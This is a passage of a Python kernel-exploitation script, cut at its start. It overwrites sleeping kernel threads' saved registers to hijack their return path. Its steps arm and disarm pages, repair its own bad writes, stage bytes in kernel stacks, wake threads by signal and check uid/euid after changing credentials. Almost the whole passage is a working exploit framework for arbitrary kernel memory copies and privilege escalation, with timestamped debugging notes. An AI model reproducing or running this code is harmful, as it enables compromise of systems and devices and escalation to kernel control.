                                                                                 struct.unpack_from('<Q', f1, 0x30)[0], struct.unpack_from('<Q', f1, 0x100)[0], struct.unpack_from('<Q', f1, 0xf8)[0]))
            assert struct.unpack_from('<Q', f1, 0xf0)[0] == KCS and struct.unpack_from('<Q', f1, 0x108)[0] == KSS and struct.unpack_from('<Q', f1, 0xe8)[0] == (fd4.RESUME if mode == 'resume' else k(fn)), 'page %d: the frame is not as written' % p
            if R2 is not None:
                f2 = L.peek(p, R2 & 0x3fff, FRAME_LEN)
                say('   the way back: [own − 0x120] %016x; second frame at %016x: rip %016x rax %016x rsp %016x cs %x ss %x' % (
                    struct.unpack('<Q', L.peek(p, (R2 & 0x3fff) - 8, 8))[0], R2, struct.unpack_from('<Q', f2, 0xe8)[0], struct.unpack_from('<Q', f2, 0x30)[0],
                    struct.unpack_from('<Q', f2, 0x100)[0], struct.unpack_from('<Q', f2, 0xf0)[0], struct.unpack_from('<Q', f2, 0x108)[0]))
                assert struct.unpack_from('<Q', L.peek(p, (R2 & 0x3fff) - 8, 8))[0] == k(DORETI) and struct.unpack_from('<Q', f2, 0xe8)[0] == fd4.RESUME
            named = st.get('named', {}).get(str(p), {})
            st['armed'][str(p)] = dict(base=base, src=src, dst=dst, len=ln, fn=mode, own_rsp=own,
                                       tid=named.get('tid'), cell=named.get('cell'))
            save(st)
            say('page %d armed (%s): the thread at %016x%s when it resumes' % (
                p, mode, base + PCB_AT, ' will continue as if nothing had happened' if mode == 'resume' else
                ' will call %016x(%x, %x, %x)' % (k(fn), a0, a1, ln)))
        say('%d pages armed: %s' % (len(st['armed']), sorted(st['armed'], key=int)))
    elif step == 'disarm':
        """the saved context as it was (the thread's own rsp and the resume address): nothing happens at its next wake"""
        for p in [int(x, 0) for x in sys.argv[2].split(',')]:
            d, pcb, fr, words = page_context(p)
            own = st['armed'][str(p)]['own_rsp']
            assert pcb['rsp'] == (own & ~0x3fff) + FRAME_AT - 8 and pcb['rip'] == k(DORETI), 'page %d is not armed as the state says: %s' % (p, pcb)
            for off, b in disarm_pokes(own, pcb['rbx']):              # 19:14 — ONE copy of rsp, rbx, rip (rsp and rip are sixteen apart): as it was
                L.poke(p, off, b)
            d, pcb, fr, words = page_context(p)
            assert pcb['rsp'] == own and pcb['rip'] == fd4.RESUME, 'page %d: not as it was: %s' % (p, pcb)
            del st['armed'][str(p)]
            save(st)
            say('page %d disarmed: rsp %016x rip %016x' % (p, pcb['rsp'], pcb['rip']))
        say('%d pages still armed: %s' % (len(st['armed']), sorted(st['armed'], key=int)))
    elif step == 'fix':
        """12:17 — the first arming wrote the return path's address into pcb_rbx (+0x30) instead of pcb_rip (+0x38): the saved rbx of
        each page (read at 12:14:42, before anything was written) goes back and the resume address goes to its place"""
        import re
        RBX = {}
        for line in open('/tmp/v19/work/console/fdlib-20261219-121426.txt', encoding='utf8', errors='replace'):   # the step log of the first reading
            m = re.match(r'page (\d+): pcb r15 [0-9a-f]+ r14 [0-9a-f]+ r13 [0-9a-f]+ r12 [0-9a-f]+ rbp [0-9a-f]+ rsp [0-9a-f]+ rbx ([0-9a-f]{16}) rip ', line)
            if m:
                RBX[int(m.group(1))] = int(m.group(2), 16)
        assert sorted(RBX) == sorted(int(x) for x in st['armed']), 'the step log does not name the armed pages: %s' % sorted(RBX)
        for p in sorted(RBX, key=int):
            rbx = RBX[p]
            d, pcb, fr, words = page_context(p)
            assert pcb['rsp'] & 0x3fff == FRAME_AT - 8, 'page %d is not as the first arming left it: %s' % (p, pcb)
            if pcb['rbx'] == k(DORETI):
                L.poke(p, PCB_AT + 0x30, struct.pack('<Q', rbx))
            if pcb['rip'] == fd4.RESUME:
                L.poke(p, PCB_AT + 0x38, struct.pack('<Q', k(DORETI)))
            d, pcb, fr, words = page_context(p)
            say('page %d: rbx %016x rsp %016x rip %016x' % (p, pcb['rbx'], pcb['rsp'], pcb['rip']))
            assert pcb['rbx'] == rbx and pcb['rip'] == k(DORETI)
    elif step == 'repair':
        """12:36 — the arming of 12:33 tested the word ABOVE the return slot instead of the slot and then wrote the resume address over
        that word (the thread's own). The values the step log shows are written back; every page is read again."""
        import glob, re
        orig, f = {}, None
        for cand in sorted(glob.glob('/tmp/v19/work/console/fdlib-2026*.txt')):
            if 'and in its slot' in open(cand, encoding='utf8', errors='replace').read():
                f = cand
        assert f, 'no step log holds the arming of 12:33'
        for line in open(f, encoding='utf8', errors='replace'):
                m = re.match(r"   page (\d+): below pcb_rsp \(([0-9a-f]{16})\): ([0-9a-f]{16}), and in its slot: ([0-9a-f]{16})", line)
                if m:
                    orig[int(m.group(1))] = (int(m.group(2), 16), int(m.group(4), 16))
        assert sorted(orig) == sorted(int(x) for x in st['armed']), 'the step log names other pages than the armed ones: %s' % sorted(orig)
        say('the step log %s' % f)
        for p in sorted(orig, key=int):
            at, want = orig[p]
            d, pcb, fr, words = page_context(p)
            # the state holds the armed rsp (frame − 8 = +0x1ff8 of the page); the log's pcb_rsp is the thread's own (+0x34f8)
            assert at == st['armed'][str(p)]['rsp'] + 0x34f8 - (FRAME_AT - 8) and at & 0x3fff == 0x34f8, 'page %d: the arming named another pcb_rsp' % p
            L.poke(p, (at & 0x3fff) + 8, struct.pack('<Q', want))
            two = struct.unpack('<2Q', L.peek(p, at & 0x3fff, 16))
            say('   page %d: at pcb_rsp %016x (resume %s); above it %016x (%s)' % (
                p, two[0], 'YES' if two[0] == fd4.RESUME else 'NO', two[1], 'restored' if two[1] == want else 'WRONG %x' % want))
            assert two[0] == fd4.RESUME and two[1] == want
    elif step == 'probe':
        """one more parked thread: its thread id tells where the numbering stands (the holders were the twelve made before it)"""
        room = L.thread_room(g)
        v = L.spray(room, 1)
        tid = struct.unpack('<Q', L.pieces(room['TID'], 8))[0]
        st['probe'] = dict(tid=tid, n=v['n'])
        save(st)
        say('the probe thread: id %d (made %d)' % (tid, v['n']))
    elif step == 'wake':
        """18:50 — NO SIGNAL (the nanosleep threads): an armed page's thread wakes when its sleep runs out; NOT USED since 18:55
        (two pages died). After two and a half sleeps (three times over at most) every armed page must be AT REST AGAIN."""
        mine = [(int(p), a) for p, a in st['armed'].items()]
        assert mine, 'step arm first'
        want, win = before(st, mine)
        t0 = time.strftime('%H:%M:%S')
        left = [p for p, a in mine]
        for _ in range(3):
            time.sleep(2.6)
            for p in list(left):
                a = st['armed'].get(str(p))
                if a is None:
                    left.remove(p)
                    continue
                d, pcb, fr, words = page_context(p)
                rest = pcb['rsp'] == a['own_rsp'] and pcb['rip'] == fd4.RESUME
                say('   page %d two and a half sleeps on: rsp %016x rip %016x — %s' % (p, pcb['rsp'], pcb['rip'], 'AT REST AGAIN' if rest else 'STILL ARMED'))
                if rest:
                    st['armed'].pop(str(p))
                    left.remove(p)
            save(st)
            if not left:
                break
        say('wake %s: %d page(s) armed; %d at rest again, %d still armed' % (t0, len(mine), len(mine) - len(left), len(left)))
        report(st, mine, want, win, left)
        say('   the console is alive: this line was written after the wake')
    elif step == 'signal':
        """THE CONTROL: the handler and thr_kill(TID, 16) for a named thread whose page is NOT armed — it must come back (its cell
        holds what its call ended with) and the page must live (passed 13:48:27, 14:08:41, 14:18:59)"""
        tid = int(sys.argv[2], 0)
        cell = next((t['cell'] for t in st.get('threads', {}).values() if t.get('tid') == tid), None)
        assert cell and st.get('SA') and not any(a.get('tid') == tid for a in st['armed'].values()), 'signal: a named thread whose page is not armed'
        L.write_mem(st['SA'], struct.pack('<QI', g['wrap'] + 5, 0) + b'\x00' * 16, 'the signal action: a bare ret')
        r, _ = L.call([(SIGACTION, [SIGUSR1, st['SA'], 0], 'e')], 'sigaction(16, a bare ret)')
        L.write_mem(cell, b'\x00' * 8, 'the cell, cleared')
        r2, _ = L.call([(THR_KILL, [tid, SIGUSR1], 'e')], 'thr_kill(%d, 16)' % tid)
        time.sleep(0.4)
        c = struct.unpack('<Q', L.pieces(cell, 8))[0]
        say('signal: sigaction → %s; thr_kill(%d) → %s; the cell: %016x — %s' % (r[0], tid, r2[0], c, 'IT CAME BACK (its call ended with %d)' % (c - (1 << 64)) if c else 'nothing stored (not resumed, or it did not get back)'))
        st.setdefault('cameback', []).append([tid, time.strftime('%H:%M:%S'), '%x' % c, 'signal'])
        save(st)
        say('   the console is alive: this line was written after the control')
    elif step == 'swake':
        """THE SIGNAL WAKE of a select thread (the proven one, 14:09…14:19): the handler is a bare ret; thr_kill(TID, 16) ends its
        select; the thread runs what was armed, comes back to its chain, stores what its call ended with in its cell and leaves"""
        tid = int(sys.argv[2], 0)
        assert st.get('SA') and st.get('armed'), 'steps room and arm first'
        mine = [(int(p), a) for p, a in st['armed'].items() if a.get('tid') == tid]
        assert mine, 'that thread is not on an armed page'
        cell = mine[0][1].get('cell')
        want, win = before(st, mine)
        # the handler is a bare ret at wrapper + 5: every chain returns to wrapper + 5 after its `syscall` and goes on with the next
        # chain word, so wrapper + 5 is the `ret` of "syscall; ret"
        L.write_mem(st['SA'], struct.pack('<QI', g['wrap'] + 5, 0) + b'\x00' * 16, 'the signal action: a bare ret')
        r, _ = L.call([(SIGACTION, [SIGUSR1, st['SA'], 0], 'e')], 'sigaction(16, a bare ret)')
        if cell:
            L.write_mem(cell, b'\x00' * 8, 'the cell, cleared')
        t0 = time.strftime('%H:%M:%S')
        r2, _ = L.call([(THR_KILL, [tid, SIGUSR1], 'e')], 'thr_kill(%d, 16)' % tid)
        time.sleep(0.4)
        say('swake: sigaction → %s; thr_kill(%d) → %s at %s (page %s)' % (r[0], tid, r2[0], t0, [p for p, a in mine]))
        for p, a in mine:
            st['armed'].pop(str(p), None)
            st.setdefault('rest', []).append([tid, p, time.strftime('%H:%M:%S'), True])
        save(st)
        report(st, mine, want, win)
        if cell:
            c = struct.unpack('<Q', L.pieces(cell, 8))[0]
            say('   the thread\'s own cell: %016x — %s' % (c, ('IT CAME BACK: its call ended with %d and it left by its chain' % (c - (1 << 64))) if c else 'nothing stored (not resumed, or it did not get back)'))
            st.setdefault('cameback', []).append([tid, time.strftime('%H:%M:%S'), '%x' % c, 'swake'])
            save(st)
        say('   the console is alive: this line was written after the wake')
    elif step == 'pattern':
        """14:20 — bytes 00..ff (256 of them) at R + 0x400 of the room's first page, the page locked: the source of a copy INTO the kernel"""
        R = st['R']
        L.write_mem(R + 0x400, bytes(range(0x100)), 'the pattern')
        r, _ = L.call([(MLOCK, [R, 0x1000], 'e')], 'mlock the pattern page')
        st['PAT'] = R + 0x400
        save(st)
        say('the pattern (00..ff) is at %x; mlock of its page → %s' % (R + 0x400, r[0]))
    elif step == 'show':
        n = int(sys.argv[2], 0) if len(sys.argv) > 2 else 0x200
        after = L.pieces(st['DST'], min(n, st['LEN']))
        q = struct.unpack('<%dQ' % (len(after) // 8), after)
        for i in range(0, len(q), 2):
            say('   +%04x  %016x %016x' % (8 * i, q[i], q[i + 1] if i + 1 < len(q) else 0))
        open('/tmp/v19/work/console/fd18-%s-buffer.bin' % L.STAMP, 'wb').write(after)
    elif step == 'stage':
        """14:45 — bytes for the kernel's kernel-to-kernel copy into the dead stack of each page (the copy reads them there; nothing
        the kernel uses lies there): hex on the command line, or @file"""
        pages = [int(x, 0) for x in sys.argv[2].split(',')]
        off, arg = int(sys.argv[3], 0), sys.argv[4]
        data = open(arg[1:], 'rb').read() if arg.startswith('@') else bytes.fromhex(arg)
        assert 0 < len(data) <= 0x800 and STAGE_AT <= off and off + len(data) <= STAGE_AT + 0x800, 'the place is outside the staging area'
        for p in pages:
            assert L.peek(p, off, len(data)) == bytes(len(data)), 'page %d +%#x: not all zero' % (p, off)
            L.poke(p, off, data)
            assert L.peek(p, off, len(data)) == data
            st.setdefault('staged', {})[str(p)] = dict(off=off, hex=data.hex())
            save(st)
        say('%d pages: %d bytes staged at +%#x' % (len(pages), len(data), off))
    elif step == 'unmark':
        """the pcb's saved debug-register slots back to zeros (what they held) and the staging area cleared"""
        for p in [int(x, 0) for x in sys.argv[2].split(',')]:
            L.poke(p, PCB_AT + DR_AT, bytes(DR_LEN))
            L.poke(p, STAGE_AT, bytes(0x800))
            assert L.peek(p, PCB_AT + DR_AT, DR_LEN) == bytes(DR_LEN) and L.peek(p, STAGE_AT, 0x100) == bytes(0x100)
            st.get('staged', {}).pop(str(p), None)
            save(st)
            say('page %d: the slots at pcb +%#x and the staging area are zeros again' % (p, DR_AT))
    elif step == 'tdump':
        """the whole saved context of the page's thread (the pcb at the top of its stack, 0x5c0 bytes), as words and as a file"""
        for p in [int(x, 0) for x in sys.argv[2].split(',')]:
            d, pcb, fr, words = page_context(p)
            path = '/tmp/v19/work/console/fd18-%s-pcb%d.bin' % (L.STAMP, p)
            open(path, 'wb').write(words)
            say('page %d: the pcb at %016x, %d bytes; saved %s' % (p, (pcb['rbp'] & ~0x3fff) + PCB_AT, len(words), path))
            q = struct.unpack('<%dQ' % (len(words) // 8), words[:len(words) // 8 * 8])
            for i in range(0, len(q), 2):
                say('   +%03x  %016x %016x' % (8 * i, q[i], q[i + 1] if i + 1 < len(q) else 0))
    elif step == 'go':
        """arm, then wake: go PAGES SRC LEN [FUNCTION [DST]] (bcopy, memcpy, bzero: DST is the destination and SRC the source)"""
        pages = sys.argv[2]
        rest = sys.argv[3:]
        sys.argv = ['fd18.py', 'arm', pages] + rest
        main()
        sys.argv = ['fd18.py', 'wake']
        main()
        return
    elif step == 'sgo':
        """arm, then the signal wake: sgo PAGES TID SRC LEN [FUNCTION [DST]]"""
        pages, tid = sys.argv[2], sys.argv[3]
        rest = sys.argv[4:]
        sys.argv = ['fd18.py', 'arm', pages] + rest
        main()
        sys.argv = ['fd18.py', 'swake', tid]
        main()
        return
    elif step == 'naptest':
        """14:50 — the call the re-parking threads live in, once, from a job: nanosleep(1 s) must take about a second and return 0 (a
        refused call would make every such thread go round its chain without a pause)"""
        ts = st['R'] + 0x200
        L.write_mem(ts, struct.pack('<qQ', 1, 0), 'one second')
        t0 = time.time()
        r, _ = L.call([(NANOSLEEP, [ts, 0], 'e')], 'nanosleep(1 s)')
        say('nanosleep(1 s) → %s after %.2f s' % (r[0], time.time() - t0))
        assert r[0] == 0 and 0.9 < time.time() - t0 < 3, 'the call did not sleep'
    elif step == 'ids':
        """the identity calls from a job, before and after a change of the credentials (the project's table: getuid 24, geteuid 25,
        getgid 47, getegid 43, getpid 20)"""
        r, _ = L.call([(GETUID, [], ''), (GETEUID, [], ''), (GETGID, [], ''), (GETEGID, [], ''), (GETPID, [], '')], 'getuid geteuid getgid getegid getpid')
        say('uid %s  euid %s  gid %s  egid %s  pid %s' % tuple(r))
        st.setdefault('ids', []).append([time.strftime('%H:%M:%S')] + list(r))
        save(st)
    else:
        say('steps: tspray N | pcb PAGES... | whoami PAGES... | room | naptest | ids | stage PAGES OFF HEX|@FILE | unmark PAGES | tdump PAGES... | arm PAGES SRC LEN [copyout|copyin|bcopy|memcpy|bzero|resume [DST]] | go PAGES SRC LEN [FUNCTION [DST]] | sgo PAGES TID SRC LEN [FUNCTION [DST]] | disarm PAGES | swake TID | wake | show [N]')
    L.alive(step)


if __name__ == '__main__':
    main()
